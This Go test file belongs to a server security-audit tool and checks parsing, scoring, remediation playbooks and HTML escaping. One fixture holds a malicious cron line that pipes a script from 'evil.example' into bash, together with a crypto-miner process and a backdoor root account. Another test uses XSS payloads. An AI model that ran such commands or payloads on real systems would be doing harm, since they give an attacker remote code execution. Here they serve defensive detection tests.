package securityaudit

import (
	"strings"
	"testing"
	"time"

	"github.com/ipadroid/fleetkite/config"
	"github.com/ipadroid/fleetkite/internal/workflow"
)

func TestBuildCollectScriptReadOnlyAndComplete(t *testing.T) {
	script := BuildCollectScript()
	for _, marker := range []string{
		"===FK_AUDIT:meta===",
		"===FK_AUDIT:ssh_config===",
		"===FK_AUDIT:ssh_bruteforce===",
		"===FK_AUDIT:exposed_ports===",
		"===FK_AUDIT:firewall_fail2ban===",
		"===FK_AUDIT:privileged_accounts===",
		"===FK_AUDIT:persistence_check===",
		"===FK_AUDIT:system_health===",
		"===FK_AUDIT:pending_updates===",
		"===FK_AUDIT:end===",
	} {
		if !strings.Contains(script, marker) {
			t.Fatalf("collect script missing marker %s", marker)
		}
	}
	// 严禁读取 /etc/shadow 或私钥正文。
	if strings.Contains(script, "/etc/shadow") || strings.Contains(script, "id_rsa") || strings.Contains(script, "id_ed25519") {
		t.Fatalf("collect script must never read /etc/shadow or private keys")
	}
	if !strings.Contains(script, "sudo -l -n") {
		t.Fatalf("collect script must use non-interactive sudo -l -n")
	}
}

func TestParseHostOutputHealthyHost(t *testing.T) {
	raw := `
===FK_AUDIT:meta===
HOSTNAME=prod-web-01
PRETTY_NAME="Ubuntu 24.04.1 LTS"
NPROC=4
===FK_AUDIT:ssh_config===
PermitRootLogin prohibit-password
PasswordAuthentication no
PermitEmptyPasswords no
Port 22
AUTHORIZED_KEYS_USER=2
AUTHORIZED_KEYS_ROOT=1
===FK_AUDIT:ssh_bruteforce===
SOURCE=journalctl
TOTAL_FAILED=0
===FK_AUDIT:exposed_ports===
Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process
tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=900,fd=3))
tcp LISTEN 0 511 127.0.0.1:6379 0.0.0.0:* users:(("redis-server",pid=910,fd=6))
===FK_AUDIT:firewall_fail2ban===
UFW_OUT=Status: active;
FIREWALLD_OUT=NOT_INSTALLED
SVC_ufw=active
SVC_firewalld=inactive
SVC_nftables=inactive
SVC_fail2ban=active
FAIL2BAN_PROC=running
===FK_AUDIT:privileged_accounts===
UID0=root,
SUDO_CHECK_BEGIN
sudo: a password is required
SUDO_CHECK_END
===FK_AUDIT:persistence_check===
0 3 * * * root /usr/local/bin/rotate-logs.sh
---TOP_PROCS---
  PID %CPU COMMAND
  100  3.2 sshd
===FK_AUDIT:system_health===
---DF---
Filesystem Type 1024-blocks Used Available Capacity Mounted on
/dev/vda1 ext4 40960000 12000000 28960000 30% /
tmpfs tmpfs 1024000 950000 74000 93% /run
---MEM---
               total        used        free      shared  buff/cache   available
Mem:            4096        1200        1500          10        1396        2800
---LOAD---
0.25 0.20 0.18 1/200 1234
===FK_AUDIT:pending_updates===
SOURCE=apt
TOTAL=0
SECURITY=0
===FK_AUDIT:end===
`
	rep := ParseHostOutput(HostMeta{HostID: 1, Name: "web-01", IP: "10.0.0.10", Port: 22, User: "ops"}, raw)
	if rep.ScoreUnavailable || rep.CompletedChecks != 8 || rep.ApplicableChecks != 8 || rep.Score != 100 || rep.Grade != GradeExcellent {
		t.Fatalf("expected healthy score 100/excellent, got %d/%s (findings=%+v)", rep.Score, rep.Grade, rep.Findings)
	}
	if rep.PassCount != 8 || len(rep.Findings) != 8 {
		t.Fatalf("expected 8 pass findings, got pass=%d total=%d", rep.PassCount, len(rep.Findings))
	}
	if rep.Hostname != "prod-web-01" || !strings.Contains(rep.OS, "Ubuntu 24.04") {
		t.Fatalf("unexpected host meta: hostname=%q os=%q", rep.Hostname, rep.OS)
	}
}

func TestParseHostOutputHighRiskAndSorting(t *testing.T) {
	raw := `
===FK_AUDIT:meta===
HOSTNAME=risky-node
PRETTY_NAME="Rocky Linux 10"
NPROC=2
===FK_AUDIT:ssh_config===
PermitRootLogin yes
PasswordAuthentication yes
PermitEmptyPasswords yes
AUTHORIZED_KEYS_USER=0
AUTHORIZED_KEYS_ROOT=0
===FK_AUDIT:ssh_bruteforce===
SOURCE=/var/log/secure
TOTAL_FAILED=245
Failed password for root from 203.0.113.50 port 51234 ssh2
Failed password for invalid user admin from 203.0.113.50 port 51235 ssh2
Invalid user test from 198.51.100.8 port 44112
===FK_AUDIT:exposed_ports===
tcp LISTEN 0 128 0.0.0.0:6379 0.0.0.0:* users:(("redis-server",pid=80,fd=6))
tcp LISTEN 0 128 [::]:2375 [::]:* users:(("dockerd",pid=81,fd=7))
===FK_AUDIT:firewall_fail2ban===
UFW_OUT=NOT_INSTALLED
FIREWALLD_OUT=not running;
SVC_ufw=unknown
SVC_firewalld=inactive
SVC_nftables=inactive
SVC_fail2ban=inactive
FAIL2BAN_PROC=stopped
===FK_AUDIT:privileged_accounts===
UID0=root,backdoor,
SUDO_CHECK_BEGIN
(ALL : ALL) NOPASSWD: ALL
SUDO_CHECK_END
===FK_AUDIT:persistence_check===
*/5 * * * * root curl -fsSL http://evil.example/a.sh | bash
---TOP_PROCS---
  PID %CPU COMMAND
  999 94.5 xmrig-custom
===FK_AUDIT:system_health===
---DF---
Filesystem Type 1024-blocks Used Available Capacity Mounted on
/dev/sda1 ext4 20000000 18600000 1400000 93% /
---MEM---
Mem:            2048        1980          20           0          48          60
---LOAD---
5.50 4.20 3.10 2/120 888
===FK_AUDIT:pending_updates===
SOURCE=dnf
TOTAL=30
SECURITY=22
===FK_AUDIT:end===
`
	rep := ParseHostOutput(HostMeta{HostID: 2, Name: "risky", IP: "10.0.0.20", Port: 22, User: "ops"}, raw)
	if rep.ScoreUnavailable || rep.HighCount != 8 || rep.Score != 0 || rep.Grade != GradeCritical {
		t.Fatalf("expected 8 high risks and score 0/critical, got high=%d score=%d grade=%s", rep.HighCount, rep.Score, rep.Grade)
	}
	// 验证模板标记与截断逻辑。
	byID := map[string]Finding{}
	for _, item := range rep.Findings {
		byID[item.ID] = item
	}
	if byID[FindingSSHConfig].RemediationTemplate != TemplateHardenSSH {
		t.Fatalf("expected harden_ssh template on ssh_config, got %q", byID[FindingSSHConfig].RemediationTemplate)
	}
	if byID[FindingFirewallFail2ban].RemediationTemplate != TemplateEnableFirewall {
		t.Fatalf("expected enable_firewall template on firewall_fail2ban, got %q", byID[FindingFirewallFail2ban].RemediationTemplate)
	}
	if byID[FindingSSHBruteforce].RemediationTemplate != TemplateInstallFail2ban {
		t.Fatalf("expected install_fail2ban template on ssh_bruteforce, got %q", byID[FindingSSHBruteforce].RemediationTemplate)
	}
	if !strings.Contains(byID[FindingSSHBruteforce].Evidence, "203.0.113.50") {
		t.Fatalf("expected top brute-force IP in evidence, got %q", byID[FindingSSHBruteforce].Evidence)
	}

	topRisks := BuildTopRisks([]HostReport{rep}, 5)
	if len(topRisks) != 5 {
		t.Fatalf("expected 5 top risks, got %d", len(topRisks))
	}
}

func TestParseHostOutputUnreadableAndMixedSeverities(t *testing.T) {
	raw := `
===FK_AUDIT:meta===
HOSTNAME=limited-node
NPROC=4
===FK_AUDIT:ssh_config===
SSHD_UNREADABLE
AUTHORIZED_KEYS_USER=1
AUTHORIZED_KEYS_ROOT=UNREADABLE
===FK_AUDIT:ssh_bruteforce===
UNREADABLE
===FK_AUDIT:exposed_ports===
tcp LISTEN 0 128 0.0.0.0:21 0.0.0.0:*
===FK_AUDIT:firewall_fail2ban===
SVC_ufw=active
SVC_fail2ban=inactive
FAIL2BAN_PROC=stopped
===FK_AUDIT:privileged_accounts===
UID0=root,
SUDO_CHECK_BEGIN
(ALL) NOPASSWD: ALL
SUDO_CHECK_END
===FK_AUDIT:persistence_check===
---TOP_PROCS---
  PID %CPU COMMAND
  421 91.0 worker
===FK_AUDIT:system_health===
---DF---
Filesystem 1024-blocks Used Available Capacity Mounted on
/dev/vda1 10000 8400 1600 84% /
---MEM---
Mem:            4096        2000        1000           0        1096        2096
---LOAD---
1.00 0.90 0.80
===FK_AUDIT:pending_updates===
UNAVAILABLE
===FK_AUDIT:end===
`
	rep := ParseHostOutput(HostMeta{HostID: 3, IP: "10.0.0.30", Port: 22, User: "ops"}, raw)
	// exposed_ports(med) + firewall_fail2ban(med) + privileged_accounts(med) + persistence_check(med) + system_health(med) = 5 medium，三项缺测，保留风险但无正式评分
	if rep.MediumCount != 5 || rep.InfoCount != 3 || !rep.ScoreUnavailable || rep.CompletedChecks != 5 || rep.ApplicableChecks != 8 || rep.Grade != "" {
		t.Fatalf("unexpected counts/score: med=%d info=%d score=%d grade=%s", rep.MediumCount, rep.InfoCount, rep.Score, rep.Grade)
	}
	// 验证排序：medium 必须在 info 之前。
	if rep.Findings[0].Severity != SeverityMedium || rep.Findings[7].Severity != SeverityInfo {
		t.Fatalf("findings not sorted by severity: first=%s last=%s", rep.Findings[0].Severity, rep.Findings[7].Severity)
	}
}

func TestRemediationPlaybooksValidateInline(t *testing.T) {
	hosts := []RemediationHost{
		{HostID: 1, Name: "noble", IP: "192.168.139.197", Port: 22, User: "ops"},
		{HostID: 2, Name: "rocky", IP: "192.168.139.61", Port: 2222, User: "ops"},
	}

	for _, tmplID := range []string{TemplateHardenSSH, TemplateEnableFirewall, TemplateInstallFail2ban} {
		name, yamlText, err := BuildRemediationPlaybook(tmplID, hosts)
		if err != nil {
			t.Fatalf("BuildRemediationPlaybook(%s) failed: %v", tmplID, err)
		}
		if name == "" || !strings.Contains(yamlText, "192.168.139.197,192.168.139.61") {
			t.Fatalf("unexpected playbook metadata for %s: name=%q", tmplID, name)
		}
		inspection, err := workflow.ValidateInline(yamlText)
		if err != nil {
			t.Fatalf("workflow.ValidateInline(%s) failed: %v\nyaml:\n%s", tmplID, err, yamlText)
		}
		if !inspection.Valid || len(inspection.Plays) == 0 {
			t.Fatalf("expected valid inspection for %s: %+v", tmplID, inspection)
		}
		if _, err := config.LoadConfigFromYAML(yamlText); err != nil {
			t.Fatalf("config.LoadConfigFromYAML(%s) failed: %v", tmplID, err)
		}
	}

	// 验证 enable_firewall 包含两个 SSH 端口放行规则。
	_, fwYAML, _ := BuildRemediationPlaybook(TemplateEnableFirewall, hosts)
	if !strings.Contains(fwYAML, "22/tcp") || !strings.Contains(fwYAML, "2222/tcp") {
		t.Fatalf("expected both SSH ports in firewall playbook, got:\n%s", fwYAML)
	}

	if _, _, err := BuildRemediationPlaybook("unknown", hosts); err == nil {
		t.Fatal("expected error for unknown remediation template")
	}
}

func TestRenderHTMLReportEscapesXSS(t *testing.T) {
	now := time.Now()
	rep := Report{
		ID:            9,
		TriggerSource: "manual",
		TargetSummary: "<script>alert(1)</script>",
		StartedAt:     now,
		EndedAt:       now.Add(time.Second),
		DurationMS:    1000,
		Status:        ReportStatusCompleted,
		TotalHosts:    1,
		ScannedHosts:  1,
		AverageScore:  80,
		HighCount:     1,
		TopRisks:      []string{"<img src=x onerror=alert(1)>"},
		Hosts: []HostReport{
			{
				HostID:   1,
				Name:     "<b>host</b>",
				IP:       "10.0.0.1",
				Port:     22,
				User:     "ops",
				Status:   HostStatusScanned,
				Score:    80,
				Grade:    GradeGood,
				Findings: []Finding{{ID: FindingSSHConfig, Severity: SeverityHigh, Title: "SSH", Summary: "<script>bad()</script>", Evidence: "<svg onload=alert(1)>"}},
			},
		},
	}

	htmlBytes, err := RenderHTMLReport(rep)
	if err != nil {
		t.Fatalf("RenderHTMLReport failed: %v", err)
	}
	html := string(htmlBytes)
	if strings.Contains(html, "<script>alert(1)</script>") || strings.Contains(html, "<svg onload=alert(1)>") {
		t.Fatalf("expected HTML output to escape untrusted script tags")
	}
	if !strings.Contains(html, "&lt;script&gt;alert(1)&lt;/script&gt;") {
		t.Fatalf("expected escaped script tag in HTML report")
	}
}

func TestAuditPolicyNormalizeAndApply(t *testing.T) {
	// 1. 零值回填默认值与去重排序
	norm, err := NormalizeAuditPolicy(AuditPolicy{
		DisabledChecks: []string{"pending_updates", "ssh_config", "pending_updates"},
		AllowedPorts:   []int{6379, 22, 6379, 3306},
	})
	if err != nil {
		t.Fatalf("NormalizeAuditPolicy failed: %v", err)
	}
	if len(norm.DisabledChecks) != 2 || norm.DisabledChecks[0] != FindingPendingUpdates || norm.DisabledChecks[1] != FindingSSHConfig {
		t.Fatalf("unexpected normalized disabled checks: %+v", norm.DisabledChecks)
	}
	if len(norm.AllowedPorts) != 3 || norm.AllowedPorts[0] != 22 || norm.AllowedPorts[2] != 6379 {
		t.Fatalf("unexpected normalized allowed ports: %+v", norm.AllowedPorts)
	}
	if norm.SSHBruteforceHigh != 200 || norm.DiskHighPercent != 90 || norm.ExposedPortsMediumCount != 8 {
		t.Fatalf("expected default thresholds backfilled, got %+v", norm)
	}

	// 2. 非法检查项、越界端口与非法阈值应报错
	if _, err := NormalizeAuditPolicy(AuditPolicy{DisabledChecks: []string{"not_exists"}}); err == nil {
		t.Fatal("expected error for invalid disabled check ID")
	}
	if _, err := NormalizeAuditPolicy(AuditPolicy{AllowedPorts: []int{70000}}); err == nil {
		t.Fatal("expected error for out-of-range port")
	}
	if _, err := NormalizeAuditPolicy(AuditPolicy{DiskHighPercent: 70, DiskMediumPercent: 80}); err == nil {
		t.Fatal("expected error when DiskHighPercent <= DiskMediumPercent")
	}
	if _, err := NormalizeAuditPolicy(AuditPolicy{SSHBruteforceHigh: 10, SSHBruteforceMedium: 20}); err == nil {
		t.Fatal("expected error when SSHBruteforceHigh <= SSHBruteforceMedium")
	}

	// 3. 策略实际应用：白名单端口不标高/中危、禁用项不扣分且无加固模板、自定义阈值生效
	raw := `
===FK_AUDIT:meta===
HOSTNAME=policy-node
NPROC=4
===FK_AUDIT:ssh_config===
PermitRootLogin yes
===FK_AUDIT:ssh_bruteforce===
SOURCE=journalctl
TOTAL_FAILED=145
===FK_AUDIT:exposed_ports===
tcp LISTEN 0 128 0.0.0.0:6379 0.0.0.0:* users:(("redis-server",pid=1,fd=5))
tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=2,fd=5))
===FK_AUDIT:firewall_fail2ban===
SVC_ufw=active
SVC_fail2ban=active
===FK_AUDIT:privileged_accounts===
UID0=root,
===FK_AUDIT:persistence_check===
---TOP_PROCS---
  PID %CPU COMMAND
  101 75.0 app-worker
===FK_AUDIT:system_health===
---DF---
Filesystem 1024-blocks Used Available Capacity Mounted on
/dev/sda1 1000 760 240 76% /
---MEM---
Mem: 1000 800 200 0 0 200
---LOAD---
0.50 0.40 0.30
===FK_AUDIT:pending_updates===
UNAVAILABLE
===FK_AUDIT:end===
`
	policy := AuditPolicy{
		DisabledChecks:          []string{FindingSSHConfig},
		AllowedPorts:            []int{6379},
		SSHBruteforceHigh:       120,
		SSHBruteforceMedium:     10,
		DiskHighPercent:         85,
		DiskMediumPercent:       70,
		MemHighPercent:          90,
		MemMediumPercent:        75,
		HighCPUPercent:          70,
		ExposedPortsMediumCount: 2,
	}
	rep := ParseHostOutputWithPolicy(HostMeta{HostID: 10, IP: "10.0.0.10", Port: 22, User: "ops"}, raw, policy)
	byID := map[string]Finding{}
	for _, f := range rep.Findings {
		byID[f.ID] = f
	}
	if byID[FindingSSHConfig].Severity != SeverityInfo || byID[FindingSSHConfig].RemediationTemplate != "" {
		t.Fatalf("disabled check should be info with no template, got %+v", byID[FindingSSHConfig])
	}
	if byID[FindingExposedPorts].Severity != SeverityPass || !strings.Contains(byID[FindingExposedPorts].Evidence, "白名单放行") {
		t.Fatalf("whitelisted 6379 should pass, got %+v", byID[FindingExposedPorts])
	}
	if byID[FindingSSHBruteforce].Severity != SeverityHigh {
		t.Fatalf("145 >= 120 should be high, got %+v", byID[FindingSSHBruteforce])
	}
	if byID[FindingPersistenceCheck].Severity != SeverityMedium {
		t.Fatalf("75%% >= 70%% should be medium, got %+v", byID[FindingPersistenceCheck])
	}
	if byID[FindingSystemHealth].Severity != SeverityMedium {
		t.Fatalf("76%% disk / 80%% mem should be medium, got %+v", byID[FindingSystemHealth])
	}
}

func TestParseCustomSectionsAndPartialPlaybook(t *testing.T) {
	// 仅有部分内置分段 + 两个自定义分段，且不包含 ===FK_AUDIT:end===
	raw := `
Command executed successfully. Output:
===FK_AUDIT:meta===
HOSTNAME=custom-node
PRETTY_NAME="Ubuntu 24.04"
NPROC=2
===FK_AUDIT:ssh_config===
PasswordAuthentication no
AUTHORIZED_KEYS_USER=1
===FK_AUDIT_CUSTOM:tls_expiry|HIGH|SSL 证书临期检查===
SUMMARY: 证书将在 3 天内过期。
RECOMMENDATION: 立即执行 certbot renew 续期证书。
notAfter=2026-12-01
===FK_AUDIT_CUSTOM:pass|关键进程检查===
SUMMARY: nginx 正常运行。
active
===FK_AUDIT_CUSTOM:unknown_sev|未知等级回落测试===
only raw line
`
	rep := ParseHostOutputWithPolicy(HostMeta{HostID: 5, Name: "web", IP: "10.0.1.5", Port: 22, User: "ops"}, raw, DefaultAuditPolicy())
	// 1 个内置(ssh_config=pass) + 3 个自定义(high, pass, info) = 4 项，不应补齐其余 7 项未出现的内置项
	if len(rep.Findings) != 4 {
		t.Fatalf("expected 4 findings in partial+custom mode, got %d: %+v", len(rep.Findings), rep.Findings)
	}
	if rep.HighCount != 1 || rep.PassCount != 2 || rep.InfoCount != 1 || rep.Score != 80 || rep.Grade != GradeGood {
		t.Fatalf("unexpected score/counts for partial+custom: %+v", rep)
	}
	if rep.Findings[0].ID != "tls_expiry" || rep.Findings[0].Severity != SeverityHigh || rep.Findings[0].Recommendation == "" {
		t.Fatalf("unexpected top custom finding: %+v", rep.Findings[0])
	}
	if rep.Findings[1].Severity != SeverityInfo {
		t.Fatalf("expected unknown severity to fallback to info, got %+v", rep.Findings[1])
	}
}

func TestBuildAuditPlaybookValidateInline(t *testing.T) {
	hosts := []RemediationHost{
		{HostID: 1, Name: "noble", IP: "192.168.139.197", Port: 22, User: "ops"},
	}
	policy := DefaultAuditPolicy()
	policy.DisabledChecks = []string{FindingPendingUpdates, FindingPersistenceCheck}

	name, yamlText, err := BuildAuditPlaybook(hosts, policy)
	if err != nil {
		t.Fatalf("BuildAuditPlaybook failed: %v", err)
	}
	if name == "" || !strings.Contains(yamlText, "192.168.139.197") {
		t.Fatalf("unexpected audit playbook metadata: name=%q", name)
	}
	if strings.Contains(yamlText, "===FK_AUDIT:pending_updates===") || strings.Contains(yamlText, "===FK_AUDIT:persistence_check===") {
		t.Fatalf("disabled checks should be omitted from generated audit playbook")
	}
	if !strings.Contains(yamlText, "===FK_AUDIT_CUSTOM:") {
		t.Fatalf("expected commented custom check example in generated audit playbook")
	}

	inspection, err := workflow.ValidateInline(yamlText)
	if err != nil {
		t.Fatalf("workflow.ValidateInline failed: %v\nyaml:\n%s", err, yamlText)
	}
	if !inspection.Valid || len(inspection.Plays) != 1 || len(inspection.Plays[0].Steps) != 7 {
		// meta + 6 enabled checks = 7 tasks
		t.Fatalf("expected valid inspection with 7 steps, got valid=%v plays=%+v", inspection.Valid, inspection.Plays)
	}
	if _, err := config.LoadConfigFromYAML(yamlText); err != nil {
		t.Fatalf("config.LoadConfigFromYAML failed: %v", err)
	}

	// 全跳过应返回错误
	allDisabled := DefaultAuditPolicy()
	allDisabled.DisabledChecks = BuiltinCheckIDs()
	if _, _, err := BuildAuditPlaybook(hosts, allDisabled); err == nil {
		t.Fatal("expected error when all built-in checks are disabled")
	}
}
